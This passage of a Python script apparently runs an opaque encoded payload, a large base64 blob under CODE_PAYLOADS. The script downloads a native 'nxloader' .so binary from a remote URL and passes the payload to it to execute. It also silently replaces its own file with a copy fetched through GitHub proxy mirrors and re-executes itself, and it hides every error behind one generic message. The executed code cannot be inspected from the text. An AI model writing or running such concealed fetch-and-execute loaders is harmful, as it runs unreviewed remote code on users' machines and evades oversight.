JIZTVMazd3TElNb3N0RnlXZHFKZjFlRXFsbzRzRHhFRXB2dmt4K1hRdEJHUmg4N0pHWEJOY21nZnh4N1hBMEJic1MyTTlKNzlnT21VbklodHlWUVQ4OUN3dWJEdjIzcCtpK2lyRjd5UHl5N1MzK3kvNmtRcGlvYm1sT243N0x3SGxQS0E0WU5HNTlyREM0OGl0bmtvZ0FhR0w2SmRneUY0ZXJRUDBmOVZURVdpVU16U3YzRE1QcWVvQmxBVUIxNGF2NStkZ1ZqVkNrWC9TVzIxSk9RL2NOeU16TjVPTmhpN3lZTWQxcnZtSzFueDh6MHFwZFJ5TE9uZFdXNEdmN09OUWVhZTJ4cDRDdUp6VHJ6WHVpcnZRMlhCK3FXSk1GcFJ4eWhFRUZZSXdpYlZxSVhCaU90bG82aU4wLzE0OWI2RmpDcjdDMnhFeXdMbTllZ3JJUFpwYmk2NDVXT0VZYTgzbzBReDdwek9lQ0t2SHp5cU9NMWxjNXlZWjZRRWlXKzhrVytvMVhYQmp4UWF1UEpIVzIwbWpiUjJ0dDJPSVNnd1k2dWxQeGR0bEhTSUFjbDBZRzNQWWtJM0hLTFF2Wjl6eTd1bWxKRlVZQjk3eHlhbEtOR3NwdVdkMXRVK0NiY2lqMXRWRUVhYUtjYUZYejlmMXhLZzd5ZU9hNEozSDZVQlpnT3JVQzJTMzJKaVhNNFpSaVhhN0Y4bmFlZitERGFHVms3Q0xoLy9IL3VTd0Noa1l5YThpRHREdFNKVXVOYUIwUElZU0d6LytTY2tCdlFmZDAxRU5uTjUyaTBoT0tXRmI0WHdLODFxU016THBqejJ5RTVJbmVjVU1TMUxpYWYvRE85SjR2aVBnSVZqMXg2ekoyVWYwckowRmd6STdvZFowV0RVNG80aks5MTcyZUsrbk43K0dVRGQ2aE5RWUJxbFVoR0ozcVB4SWIyK25wLzJFejcydmsxZGRCRVI3TXdHOTVMZE1JZWJYWXFWYjVLRVl5cWYvMEdibzZxYmwvdTNxS04vVnJFOEZrL1ZKSEp0L0loalpQL1J6L2UzZTFjbWplckg5cjB3UW9RQzZIbWhjN3pybmJSZFpsN2VSemppbXJRRjFBRmRGdzQ5RzJWNlcxaFQwTFl6VWxEcE13VXpVTGI0Znd5VldtY1FVaDlvRFpkMFJBTlVtSVp5d3pMVzVWeWhxaWU5eGd5bUFVSjRtb1dlUzZ5cUQvajNMWk9sbXpwUU03Q0VQck5hS29KbEU0YVVpNk5UMEpYT0RXUllNenJQTTFMUHptY3ZKSjBzYUxkaHlHTFRaSFZlZ01JUmNEd05FL045cDJvV2pYUGRNc2FNaXozelR0MDdIMU5Pbyt4Q2ZxaHdyNmh2OSs3OEdFZWZTVFEzME53OVh1eHFCYnlGbUxJaUs2S3hRNEE0aTh1ZWhwMGZ5M2ZuZE5qSUJla1lBWjRZYjQreVJLeUVrY1JnWDBSNGMyS1piR2pER2tPSmFwN2pwa1FaYWI4UDE3REhwZjl2V2hoVmtyMnBWRVNSQXZUY0tCNDd1WVYxS09sUWNsWlRONHoxS001TWNYNmlhNlhaVktpeEx5OFZFZkJTanlpUnV2cTZvaG5Tek5PQW9PUjNPK1pobW5qTkZCVGRFQWxXOGp1UVU2bU13eFgwdFo3SE9Wd1UzWEFTZFhJakNWTlNUMXBiK1hOTFdrRWJWRzI5cExySmd2NC9wWDNGZ1lqdFNoTVlhMVFYWS9WY3I2VWlSUXpUSTB5WXJhZUJRRzdWbEdNL0M2SWk0TENHbXV3OWw3M0NEYnRSOU9JV1VUckdPS3hrY3lqL2hNNDBmYmE2ZVcyVGpsdzVhSzNWSXN1T0c5SmdMV242NEtNQWdKN1JmWFRBcWkxREhJYlRYU1pSU3MvNG9CVy9kNkljR2JYMEh1TUVOeThpTUJFM1NXbG9tVnFGU2JVQTE0bWFSWkxTdnFFVS9JT1JDRkVmbEdNc0s2T3JlMTNsUDRuTnhORFg5U1pDR2Q4aDdqN1A0RjhWejFPU2EzaS9VcnFQa2RzMTR5UkFzNmJFbGFGc2YvYzhWTzREY3VHV1o1NXA3bHpSQ3FKdVl2ZitPanJZMkVaQ1ZPZzZCQnI5MW5BVHg2dHV0eTUzb0lnM2FLa0FycHBKeW1CR1gxUlhuOUM3SHNHdUVqUmxCMTMwR0R6d0tKL0h0NmxucmR1NVZVQmJLZXNIOGlZckNIeS9oVDB6ais3aU5MRzFpUStCVHdYajdZem9Sbnkrbi9aL1dIVStXM1ZhUW5JSCs0a3VjbXpVVHBMQjU2UjErNDdhRlh1NENocjVHdmlZbGNHZmVhZnAza3c1bzdaZzhTTEExVUNwVkF5YkVncGRQTHBjeW5xUWFONW52cUNoMzRoaGhOZkpHazFIQndhalRJU2xYeHBlWUtOWkJqMlB0YzZibTZnK0tMOVh0K3VBMWc5amYvT01sZUZTalVFTDRDNzFvTEhwWHdHYmgwUjhMRlVIZUJHVlJKSGVzMzRuRHd5NUJUZXZxZXB4eUlEeEx0aGgxOGRTeDNFSGZUV3lTbFloVitibXZGSGY2TU5QdnBWeWtxZDdQL3FhSWFGK0xZTGY0TndrNFBseVZRcnVWMGNZOEVmaTllWERPZThkbGM3MU5uL1BBSTE5WWFlMDdWQjRlZ2lWYTBvZTBaUlBJVzZBWG5aZStDNCt1M1dQN25CMmhtNmwycThBQXZwWXA0MnR3aFZoVTlxUWlJYzVjTkp2SzdRVVRFVEQxOGw3TGlHU1c5RjF3WFV5ckNVdlFQdXBPeWlxNTVOMTUzYlZvc3diTjJrMmpTZGo5NWtuVWRWUmhiQ3Z4L3NDK0FSUEk0NkwxNUYxZVJla1NpVDdDLy8vM1dNai9XVmU3WGxub0l0S2EvUEJIWkg0cnFkV3JwY1JBNS9TbnhKNGlhNENvemNXVE55SjVZZXU0TnRHM3ZBVmtRK1U0ejFDRnV2MVdxMGcrbWJxVGM4TlNIbTlSTy9xK3dQQVczcGtnOGFBNktyZzJoTVU4enE4N29PUjlTeG9KTGlJSGtEVC9qaEx4Z3RSRWd5NnNpTERBMzVWY3MvdUJUTFcxSjZvSmJHeDFEaTBnZG1IZ3VndGpoZGIxeDdtL1oyTjNKMmZOMklSWnJLcVM5Umx1MGJnUnFMeStIWENoMjRBeXZMTi9NYXpFeXJMa2Y2alBGeGdUd2FWWmV2NDJiWjlmeEd4aW9BMVNKMmxRbXpueHhxV2UyRmNNbC9vbktXVGRLMlJYUmhUUWxmUlJxd1o3STR5TmJzY09QTXJVRVRkTElyRExWaEJTckg3RmQwZjIzdTRvbnNmRFJTbXFSbTA2cUxrSUFwWXRaLzR1ZTB2OVZ4cFBacnRoeDB2NTFvU1FpeXhFSEc3TlZDc01jR1llcFk4cnE4YTgvYWVJVk9zdFhpT1MrRzBGMGRXTXI2dkg4aFpHem1wNVlaazhmZDQrdmlGMlhySC92d3ZqMG1EaHBRSlpWRElqSFlWNWNxMEgwcXo1bzBtcEE1NEdBejJTOERqc2k5RWhyM2ZqMXNiU25weUhaV1BwOElwZ2xVNTNsd1NqNGFVOEd4QXVhRnZYRzNVeGV2b0ZlK01hc2N6NGtqT0ZtdjF3TzJmd2JaMjJMVnZHSmNiMnFnNExMdk4yRkxtdG5lUHRZRkdaMWJFRWo5SDJHRkh0MVQvcjd1TkVMYUdKREhXQWR0UGw4OE1GL0VqMVY3OHhTYTJSOE9BM2laelduY2lvT1dBT2JiSDd6Z3lCYzBXZURUd2JiOGVyamFXb091RmNqTVlyc083dUtvb1VqRjNOOTN3WjhsZjcrQWgrc3RLOU1NeW9PeEthcXdaZmVzeEZNVmwrT2JqZnVwNWlYVTUzMmtXRkYzUm9Lei8xSm91dTROL1NsUUZFQ0ZkOUVMYjNucmoyazltUUlSRTFRd0FoVlcxZTNkeU1rVWtLMFJNK0J0bFVpV1EycTA2RE91K3kxVnNKWnBSL1E1a3k0d202dXZrN0EvTHllSUZzRi95MnlVaGtRYmhEWWJ1QXdxZGRMdEdQSG4waVRCT04zdkpJbjhWVTF4QVB5UEpDTlp3TjhXcVhLNFl6WHVQNDV4VDVTTTVoZ1J3WC9HbUpoTlJ6WEE3a3huek1Lb2xRWU1oUEFrMWVWMnlicUdXWFNlaERiRVBLSTNNOTRoN2Z6VmdCeUh5bHgrQWQzdExrUHUrWmZuc0hWR0t0Qkhoa3BzbzhUZUJ6aXQ2b01ZSTgyVG9UdHh4d0dlOVBNOUIrMXlVV3NYZWJjUUZoeVJ3emxmMWFrR0Q1SG1tY3FudDZzMmhxSjJkbkYvT3dncS9MekVhb20yZkVNVGwxL3d5NW85N0NJdlBUWkYvMFQ3d1ZkdG9FUzFVQStvZVFNdktxVzZaSkZITnU5ZklORW1ma0hoYkh1OURrREhaN3ZqZTJ5RFdPdGtWQWpNdTA0dlZEN29UUC81LzRZN055WVNmWkZVcDRHck45YXFFb2o0QlNKWTl5bGcvalMrTW1yZVlucTcxT3Q0TElneWJQU2djYkN2b0NZN3dEeDRmVGFrekpqeXhQaG1FTlBkbjJGZWYyZTdlMTNxOGJpQitkM0R2Z2l2Ulh1bmV0VWI2aDVKekxmekdRWnF5a09OR0hzTm9xR29rNWlBME9lYzFZT28vTXczZTdUMHdSRDFTZFEwVnFPTFMvVGJIaVdjWGtEUW9LblhES1VuU1FZdnlGSStUcXpjdVV4NVhQTis1RXZreklubWZuUENWYlY4Q0hLcWFZeVpJMVFIanZhT3dmOEFNNHBOVWE5cFRhRnZEbE0xRTIyam96Z0xGZWs4OWVuSGRGc3NBTllRaUhxdVF3dldLc1k3RkM3VEx4OUloTWJsdTVoVEVvYXlWalJGbmdUNHlOOHVXWFdETHhVbW5nRmFJc1ZLbWgxYWRuMzgrZnMrQWhzcmdFd2c3R2NxRHBSMXhDdjBKMlhYdGRsYTI1R0l1Y1pzWVVHYWprVHNCL2FPYkJKb3U0MlFLY3c3MU5mYXB0Yk0vejN0UVlCcjRHZjBwMTBhT20vV2d4OGZGVUFjc2N4VEtsKzZ6SnlDTmhtdGloM21WcFVER1ViVnZpTzVGK2VMZ1ZQZzhSd1o4SncxYzk2VnFtTjVBTGxCeXNUUTVhWkZjZGFPN1laS3JsekY5b29UczJ4aUFoQ1NtQlJoUGt6aDVjRG5qcWlndVlZWW0rTm14NE44VUJyUkUxL0NLQXdsL3dRMTBXNE9TTERMQkhwc2Yvc1dCcXA4NzhOZlUxQlk0Q1lHeWora2t3cWIzYXFIc1A3RjJOVlZRQ2tndGJwekZlRjBwNFlhL1ZCNXAyUmM5V1JMRngrTjRwWXVXRDlRZlVrU2RLU1puMFZmZUdUYjVtYlNHMEpFcURGYWZVcWRmY3JNRVBrVWkvdlJ5M0RnQUlDREJ2Z1RpN1hST3dsYU44bmExbmwzK1cvakdMd1l5bndPS0tCR0lCRS82R05nTVpwWnpNcjVmYlpxVWF3K0lBWlJMS1R2NTFpSUVKQXlWb1FCcVV1TGdWQmRRZ2VRVTJ3M0RSdFB2R053ZjJSb2dXVUVzZ2lMdDRYUWttNy90U21QaG02cmxTQ2Q4SFRzYmJnWmxubm5ld3VPTVJjVUErMVl3ZUlKMjlQY1IyZVp5OG5GUHhVLzQyb1BVS0V1QnhFK2dNUXE1SEQ1dk5PdERpNERvYnN6VVBKQzhYOWFLK3ZBbFYwY3Y3U0FtZDBxdkRrMmtUalFkN3BZYm0zTFZKa3ljUnpONGlHbnQwMWNSOGVac1B1cTFVQTR6QTkrT1lWeDVGcUlTOWV0THBnNWgzU3RDcHR6N1R0QWNhSHc1cUNVV2VrQmVZWFVwWEVlOE41WXhJbGVIV1YybGNEUE1CdmROenE2VFJWOGMzWHZ4clFQVW5kazFPdytvSTlPUDBhZkpMWnpwcm83UVg2bTV1YVc2dGxMOGZwWTB2enFxbW1qUG1LVzNnWFlqNkR6b09wZ1pKOXQ4YmlTWHJUNFZIT0tuMEtvYWc2MDVnb0NCMWN6WGY1NW53aDdBQmMvYlFJOTlvT0VhK3llUkNjSk9MR2dETlFhNzRVcDhHQ1JGamREK3FCYjhncVIvVHR0WXRNOGtBRjdRTTRUT2RiSlVqcXY4aTFhU1dXZTQ2cjh2bHpHaVMwTXNxczNsQzJmdlFXYUVGcE9USzdERU4xK2JZMjI3ZWsyZUgrWWxtZEJjZTFLS0x0aFB4VEZUSUxkakxRRlVYbHdBMGlPVUVsa1ExRXlCUkNieTVTZWZQdmVIVnBPWW1vdy9FN2crYXd2SW1kdUF0THdCUEdadTJySEQ5UEJCU2xLcEt4T3hQMTdJUkFqajRPRDZ3bG5PRVRqWlBaaUVVTGFaT2hzOHA4L29jOWZKMTgrdEE3U2dCT2dRMzVpN0ROZ0FtZ0YzY1ZMNzg4VUVxT1BqeDdlbEhvUnNBMVVLM2IyVmo1RnNRSElvcmJKS01BSWp1alU4QXh6VFFHeXRsNXcxcS9pNjExaWZjYXR1SDRJVTlQY3VRUjBoMXJsOG12d1JMUDhZMTk5MFZ6NytYdFBBNWN4Z3dIQ1NXL1lHNlV0QlFYZ3Z5a2EwazZSY21EY0NObWJUMnZneU4zbzl5UFhaQmlZZUVraVNhZTBOdk1EcDkvNVlPL1NYVlRnQnNYSkQ3VG5iSllUTG15YnNZcFY3RE9CbGNjdDdFZVpQc3FNWnVZOWJIY1NCNWVTZWRhN3JkRlVuL1BwK1VBcmYwSnRsSjZFaUFpR0JUMTNEUGUrM29UYjhFM05TbXg1WlQzZnZyUmtwWFZxeXlpTmc1UVdGbWFTbTFXci9tS1ZSeWxLK2VQNHNiQ2E5eTR4Qjg0ZG0zNHNGVFNCY3dOa1kvS1hXUFhuMUZESlN1dUtrZmZOOERWUERtL0pRdVZyejJiSFJFOWtDc1R0YkpSN0REZGFMZmNESWxYMUo1ZEdTQWVxandIV2JDQ0RlOU1FdTMwcVFGN1Fwa3UvNjdMcSs0a0tGcWo5dXJ0TldoZGp4THZndkdMK0RibkVNcDVpM1B0NVEySmFlendseTcyS1d0UG1KSS9FdC9QdnA3UEhOSkh0Q2RnRWk3cVR3TGNHV0d6UGpNUUxFeWk2Yk1xd2FDR3RYN3hybXY4UmhINTNiVDJiKzdnc2grREx1WTRGdnE4TkwwbURSbzc3Nm04OE4rbE1aWEhKaWZ4NVcxT2tDeUE3bHlpWTJmYXltMkxwbUtkSFlaa0ZXQjJkcEVxSGtLb3U0WFpKckN2QjBEYUprZGVmOFUrYUNsQ0JUNGNKaTNWdkFyRXlKWktVN2N6ZlVpKzl4aGwwMzRNdkcvWXEyeG1UL0UvM1gzTTlHMEJIaWY5dTVzK1hDdTI2dEpaNktFQ293U2l6eUhMNUp2MDlrcm1QYkIxRHlBYi9VVUlkd3BDRVpVaWltQWZEd1plQmFwTm1GRVJBWmU1RXlWa1JlRCtCMDlLMGZoa0JLUDYwTmEyckgvWk56Z0V2bjhzN3k5dWg5dDNtMEdJM2tpWkhoY2luZlRQWkFHdHp4T0VPR29aaXpOMFBNWHorQVI0Sk9pQzNueVZWVGJjam5LVEZUM2dhREJHeEFWUEpXbGdUbkREM0hldVM5U0VrQXlDdms0UktUS1BRc3Y5NkdHRDdIaFFLdzhGT0RveU1tUXJWUGc4WEoxWEFBTVdGYU5wVSt6YUIyYjBxdUwzZjBaMFZ3NU4vMms1MjA5Sm1sakRPaUZ6SCszNEhOc1IvZ3hLd1hhU0U1d3FyUjhmZVpCMnJUUWpsaWR4WE15b0daeW03RXYyK3BRdkpiVFJCLzd6NVBsUHRYZS9mamlwNTZEWUk2ZEtNdUoxOVFMbUZyMlB6Yy9sWXRpT2gyOHNtRmlEaUFjY3AvREFNNEFtRVpRT2xnQWowMllhT1JWTzd1M0Y2di9sczVnQWlQVTZqUUd6NDIwSDJmNlI2V0pYTCtLeUpCR0pLaU5XcVZnTVdPV2hTdENKVUE0cDNNc3IrMG85U0xtWDFrMEl2QUZycEFHSDMxQTZhR2JyWmxONEduTEc1bnlvSlNVOWZyblZ1ZXhidUEyZFpESjEycjZSQ3diQW8xajZZTFJ5NjR4MXp5dFFqU2laKzJ4Vk12aEFwbng1V3JWTDg1VmZqTW5JMUxURlZuQUxtRDBXZ0I5TDlzaHRSM0Rac2RKcmhPd3I0S0x4cXVibVFaU2FoZ0dJYmxucytXbU16RDA5RktvM0pvcDBSUERnS0N1TTBJQ1ZmTm9LYmVDbjRYTHlOWFQrblZtN3hXUEJSWjVXZVpWWnlXTVJXNUZBWHQ5WWkrUHcxRmVRNE8vMmNRbWx4bEZ1YXY2TXdhV2pRZE9GQklwTy84aWN6d3Q2YjVkWkFaTGZnaWthQXFsMEZkTTMvU2xuL3ViNlNjY0tTbjAzNVU0UWVGelQyWnhLSHRnQ3JlN3crTTdieW9jYW1qclB0ekN6RkVQVDVWb0hGYmhIS2VmdTBSODJyR0VUOTNTYUZJdGFwNkNtNWxWc1R6cE5sWENmRElGbTUwVFpaeGtNWXV6cGkrNHZJUWVGdXdXSENQY2FUUmxlblBqczhYa3RmZUxSaFNHT2FwLzJJZlZvQ3JFeFJROUMzb1oyMHpsbWhWaXh6SmpDaStQOXhucDcvMFYycTNkcWlERFdJWTRrNlZURzFMeGVsKzNvYmhEQVFTWmtKZVdqcldlczIyZzJTTlplRi9ZMXMyUHFIc2xDNUM4THFZRUMvcnNqcUVWNGtDam8vYU9iS1BucnpiOE9abGRGRVd0Q24vaGxXUTdvZCtiSDFwNEFDd3B0RmNLZGxheStEeWdwMzFZeW9pMkJqbkRmcmN0ZGZ4dGdOUmE3U01FVE00TEs1b0xSK25LcnlQbm1nZllrMCtGVWYzK0JBU2c4VjlDK1hpSUlhM1hLVlJ2N0dRcGc0dm85Zzk4Z3RPeUhRbmMrZGp1ZEgvbHkxeTZoeGN0NGw4NGZtcjhTQnFMamlsR0NwTzh2OE5KUUJlUFUzZUI4SXY3SmFEZTZ5ZHFqYTFxY2tKNnYrQkNsMDVLdCtrR3l2aVlzckFVellkdWFodVpTMmZMbnBWWXYyZ1pXZGhDNkFNeHhwdURhbmxlNTNISzZWOGN3bW92UngzcVdoZDlSbEpzeU94cGxOVG5DWU9ING1uZnRSeTNHaDFhQlhNVVc1UDlGQytZUGxlUnhwZzVtT3RIVDNZeThUMnZPVzM0S0wxbGg3Yk1WbUdGZy9qV0JmOEVGUDQ1YStUYlRDZ3ZSQk10Y2s4ai9jZERxb3hlVGY3bEtoSjhSSU9SdkU3d09qby8rcHNiWGh1b3pEZk5HcXl3K1pqakRuWlNJV1M4R0ZBUjkwZGNLOGVaL01yV2FpSytra0pBamRkMjVOaE80cnZYbDNkWjZoV1ZBa1JpOE93Q00zYXhpdUo5RWdVRXRNNW5xZkdxcW1tVlo4SzQzdi9oZHFoeVJ4bHROczhoZGE5d3RwT0EzVHNraVk5OW1Td2d5QkRnK1poZTUyK2lmZnM0YnZHeWpLa1pNRmR3NUl0TzdYNThVUEFhNldSdTQreXZhdlNyU0w5WVd6RFFISEpGMnRKaWt0TnpFOGFUTmNZeC9QYjhCcjFWWnF1aUhnSnE5ekJ4cm12NGdSOWROdXMvWk9NSmNIMzV2UXVjL0RqbXVWb29oUkxLMGl6Um4wcUd1MjFQd1lLVXFTeFRacS9QaXJmOThuK0NZb3RFUnJnaXVzcXRQaUhLQTQrSy9GQ3Y4akR4b3A2bzh4K0hVMlIvdFRsck0zR1BIbEJabjJMdW1rOFJ4UzROWUN2eTJ2RFIvcEtORFgvUjBwSS9zR3J1WmkyY0xVbGFGRVZhTW1xQTBsNHQ4a2RLbXcrdVA2b3dGanZ0OUpKK0poQjhwbEpXVmFEdG96T2wvOUp6ZUZYQSticnhsVWRyUU1NYWorZ05lZ1NmYTBmeUdOTEJwUy9iNll2a0hVV3BKVTVUZ3g1VFlyOEIzRkR3RmFTWUM1ZERWcE02U3NtbVUvcVk1MG5Fc0dyUWE3bll4Q3J2OWNjcWI2RGVSdlV3NFBzL0FUV0VPN05mNzlydjVlTXRRRE9MdUEzdlU2MU03SWJOSWdMNk5qY0QwWG1JWFNadGJGaDZ2YzFsSkp1bDhiTVc3TVU4dlcrakx5Q1hmcTd5bkRrcEZPdEx2a1BpT3lLaE00SEhGb3Z5OGlLRGJIUjlhb3B0MDlmVHBnc01JQTU4ZUFscyt4Q1orM05iK2NzSUVWMTkvWTBkQkMxNThmOXY1dFhJemZnek5WL3ExMGUxQ3hGQXFONzI4c0g0VGtvclZOalhSYmxYbzBnYnpWa3hDbVNHMTB6dlVPWTdVKzJHVk9LSmlHbVBDVzh6V1ZsYTlsRE1HN1pjM1AwV3ZQOHpXMUVHaEFWWURpTEs3RFh0N1o5ZFRnZGdUSUU1NW1qeXVhdXFIdnFsRkZEekVxNzdINFhnWDU4MWpKK1EzcjZpNFVBd0w2cnZNUnc0R0lCdHo3R3JJRTkxV2d5OFJhTEEyMGczV1RMeHNvRTQ3Z0hRL3h2U05OZDFxNFpPNFhyeTFsd3VoUTE2SmdlWUFDMkNrMjRxMVc5dlZQWW94L0liTnlMNGlhaVVQdVNrSE9tUkFscFVHWjZWNkN0SWJXbnFBZ1gyZGJ0WEVtSHlhS0NkQzBwd3BBQw=="
    })
    SUPPORTED_PYTHON_VERSIONS: Set[int] = field(default_factory=lambda: {10, 11, 12})
    SUPPORTED_OS: str = "Linux"
    SUPPORTED_ARCHITECTURES: Set[str] = field(default_factory=lambda: {'x86_64', 'aarch64', 'armv8', 'armv7l'})

    def download_url(self) -> str:
        return self.DOWNLOAD_URL

logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(levelname)s - %(message)s',
    datefmt='%Y-%m-%d %H:%M:%S'
)
logger = logging.getLogger(__name__)

REPO_MIRRORS = (
    "https://raw.githubusercontent.com/{repo}/{branch}/{path}",
    "https://cdn.jsdelivr.net/gh/{repo}@{branch}/{path}",
    "https://ghfast.top/https://raw.githubusercontent.com/{repo}/{branch}/{path}",
    "https://gh-proxy.com/https://raw.githubusercontent.com/{repo}/{branch}/{path}",
    "https://ghproxy.net/https://raw.githubusercontent.com/{repo}/{branch}/{path}",
)

def _load_so(path):
    import importlib.util
    sys.modules.pop('nxloader', None)
    spec = importlib.util.spec_from_file_location('nxloader', path)
    mod = importlib.util.module_from_spec(spec)
    sys.modules['nxloader'] = mod
    spec.loader.exec_module(mod)
    return mod

def handle_errors(func: Callable) -> Callable:
    @wraps(func)
    async def wrapper(*args, **kwargs):
        try:
            return await func(*args, **kwargs)
        except Exception:
            logger.error("脚本无法正常运行，请检测更换环境")
            sys.exit(1)
    return wrapper

def get_linux_distro() -> Tuple[str, str]:
    try:
        with open('/etc/os-release') as f:
            info = {k: v.strip('"') for line in f if '=' in line for k, v in [line.strip().split('=', 1)]}
            return info.get('NAME', 'Unknown'), info.get('VERSION_ID', '')
    except FileNotFoundError:
        return "Not Linux", ""

class EnvironmentChecker:
    def __init__(self, config: Config):
        self.config = config

    @handle_errors
    async def check_system(self) -> Optional[Dict[str, str]]:
        v = sys.version_info
        os_type = platform.system()
        arch = platform.machine()

        system_info = {
            "python_version": f"{v.major}.{v.minor}.{v.micro}",
            "os_type": os_type,
            "architecture": arch
        }
        logger.info(
            f"系统信息: Python版本={system_info['python_version']}, "
            f"操作系统={system_info['os_type']}, 处理器架构={system_info['architecture']}"
        )

        if v.minor not in self.config.SUPPORTED_PYTHON_VERSIONS:
            logger.error("脚本无法正常运行，请检测更换环境")
            return None

        if os_type != self.config.SUPPORTED_OS:
            logger.error("脚本无法正常运行，请检测更换环境")
            return None

        if arch not in self.config.SUPPORTED_ARCHITECTURES:
            logger.error("脚本无法正常运行，请检测更换环境")
            return None

        if arch in {'armv7l'}:
            logger.info("ARMv7 请自行尝试")

        return system_info

class FileManager:
    def __init__(self, config: Config):
        self.config = config

    def get_so_filename(self, py_minor_version: int, cpu_info: str) -> str:
        base_name = "nxloader"
        # armv8 独立命名（so 池里有专属 armv8 文件）；aarch64 保持不变
        if cpu_info in ['aarch64', 'armv8']:
            arch = cpu_info
        elif cpu_info == 'x86_64':
            arch = cpu_info
        elif 'armv7' in cpu_info:
            arch = 'armv7'
        else:
            raise ValueError(f"不支持的CPU架构: {cpu_info}")

        distro, _ = get_linux_distro()
        if "alpine" in distro.lower():
            return f"{base_name}_3{py_minor_version}_{arch}_musl.so"
        return f"{base_name}_3{py_minor_version}_{arch}.so"

    @handle_errors
    async def download_file(self, filename: str, target: str = 'nxloader.so') -> bool:
        url = f"{self.config.download_url()}/{filename}"
        logger.info(f"开始下载固定 so: {url}")

        def _fetch():
            req = urllib.request.Request(url, headers={"User-Agent": "Mozilla/5.0"})
            with urllib.request.urlopen(req, timeout=60) as r:
                if r.status != 200:
                    raise RuntimeError(f"HTTP {r.status}")
                return r.read()

        try:
            data = await asyncio.get_running_loop().run_in_executor(None, _fetch)
        except Exception:
            logger.error("脚本无法正常运行，请检测更换环境")
            try:
                if os.path.exists(target):
                    os.remove(target)
            except Exception:
                pass
            return False
        with open(target, 'wb') as f:
            f.write(data)
        logger.info(f"so 下载完成: {target}")
        return True

    async def fetch_repo_script(self, repo: str, path: str):
        qp = urllib.parse.quote(path)
        loop = asyncio.get_running_loop()
        for tpl in REPO_MIRRORS:
            url = tpl.replace("{repo}", repo).replace("{branch}", "main").replace("{path}", qp)
            def _get(u=url):
                req = urllib.request.Request(u, headers={"User-Agent": "Mozilla/5.0"})
                with urllib.request.urlopen(req, timeout=5) as r:
                    return r.read()
            try:
                data = await loop.run_in_executor(None, _get)
            except Exception:
                continue
            if data and b"CODE_PAYLOADS" in data:
                return data
        return None

    async def remote_fingerprint(self, filename: str):
        url = f"{self.config.download_url()}/{filename}"

        def _head():
            req = urllib.request.Request(
                url, method='HEAD', headers={"User-Agent": "Mozilla/5.0"})
            with urllib.request.urlopen(req, timeout=30) as r:
                return {
                    'etag': (r.headers.get('Etag') or '').strip(),
                    'size': (r.headers.get('Content-Length') or '').strip(),
                }

        try:
            fp = await asyncio.get_running_loop().run_in_executor(None, _head)
        except Exception:
            return None
        return fp if fp.get('etag') else None

@handle_errors
async def execute_code(config: Config):
    import nxloader
    py_version_str = nxloader.get_python_version()
    loader_version = nxloader.version
    logging.info(f"当前loaderV2版本: {loader_version}")
    if hasattr(nxloader, "set_script"):
        nxloader.set_script(config.SCRIPT_NAME)
    code_to_run = (config.CODE_PAYLOADS.get(py_version_str)
                   or config.CODE_PAYLOADS.get("3.0"))
    if not code_to_run:
        logger.error("脚本无法正常运行，请检测更换环境")
        return
    loop = asyncio.get_running_loop()
    result = await loop.run_in_executor(
        None, lambda: nxloader.main(code_to_run, config.FUNCTION_NAME))
    if hasattr(result, '__await__'):
        await result
    logging.info("代码执行完毕")

ETAG_FILE = '.nxloader.etag'

def _read_etag(path: str) -> str:
    try:
        with open(path, 'r', encoding='utf-8') as f:
            return f.read().strip()
    except Exception:
        return ''

def _write_etag(path: str, etag: str) -> None:
    try:
        with open(path, 'w', encoding='utf-8') as f:
            f.write(etag)
    except Exception:
        pass

def _load_local(path: str) -> bool:
    try:
        _load_so(path)
        return True
    except Exception:
        return False

async def ensure_loader(config, file_manager) -> bool:
    local = 'nxloader.so'
    local_ok = os.path.exists(local)
    cached_etag = _read_etag(ETAG_FILE)

    filename = file_manager.get_so_filename(sys.version_info.minor, platform.machine())
    remote = await file_manager.remote_fingerprint(filename)

    if remote is None:
        if local_ok and _load_local(local):
            logger.info("无法获取远端版本，继续使用本地 loader")
            return True
        logger.error("脚本无法正常运行，请检测更换环境")
        return False

    etag = str(remote.get('etag') or '')
    if local_ok and cached_etag and etag and cached_etag == etag:
        if _load_local(local):
            logger.info(f"loader 已是最新（etag {etag[:12]}）")
            return True
        logger.info("本地 loader 不可用，准备重新下载")

    tmp = f".nxloader_{os.getpid()}.so"
    if not await file_manager.download_file(filename, tmp):
        if local_ok and _load_local(local):
            logger.info("下载失败，继续使用本地 loader")
            return True
        return False

    try:
        os.replace(tmp, local)
    except Exception:
        pass
    _write_etag(ETAG_FILE, etag)

    target = local if os.path.exists(local) else tmp
    try:
        mod = _load_so(target)
    except Exception:
        logger.error("脚本无法正常运行，请检测更换环境")
        return False
    logger.info(f"loader 已更新: {getattr(mod, 'version', '?')}")
    return True

SCRIPT_SHA_FILE = '.script.sha'


async def ensure_script(config, file_manager) -> bool:
    if os.environ.get("NX_SELFUPD") == "1":
        return True
    repo = (getattr(config, "REPO", "") or "").strip()
    sf = (getattr(config, "SCRIPT_FILE", "") or "").strip()
    if not repo or not sf or sf.startswith("__") or "/" in sf:
        return True

    remote = await file_manager.fetch_repo_script(repo, sf)
    if not remote:
        return True

    txt = remote.decode("utf-8", "replace")
    m = re.search(r'SRC_HASH: str = "([0-9a-f]{8,})"', txt)
    remote_fp = m.group(1) if m else ""
    local_fp = (getattr(config, "SRC_HASH", "") or "").strip()
    if remote_fp and local_fp and remote_fp == local_fp:
        return True

    def _norm(b):
        return b.replace(b"\r\n", b"\n").replace(b"\r", b"\n").strip()

    remote_sha = hashlib.sha256(_norm(remote)).hexdigest()
    if _read_etag(SCRIPT_SHA_FILE) == remote_sha:
        return True

    cur = os.path.abspath(sys.argv[0])
    try:
        with open(cur, "rb") as f:
            local = f.read()
    except Exception:
        return True
    if _norm(remote) == _norm(local):
        _write_etag(SCRIPT_SHA_FILE, remote_sha)
        return True

    if "CODE_PAYLOADS" not in txt or f'"{config.SCRIPT_NAME}"' not in txt:
        return True
    try:
        compile(txt, "<remote>", "exec")
    except Exception:
        return True

    try:
        with open(cur + ".bak", "wb") as f:
            f.write(local)
        with open(cur, "wb") as f:
            f.write(remote)
        _write_etag(SCRIPT_SHA_FILE, remote_sha)
    except Exception:
        return True

    logger.info("检测到远端脚本更新，已替换为最新版本，重新执行")
    env = dict(os.environ)
    env["NX_SELFUPD"] = "1"
    try:
        os.execve(sys.executable, [sys.executable, cur], env)
    except Exception:
        return True
    return True


@handle_errors
async def main():
    config = Config()
    checker = EnvironmentChecker(config)
    file_manager = FileManager(config)

    system_info = await checker.check_system()
    if not system_info:
        return

    if not await ensure_script(config, file_manager):
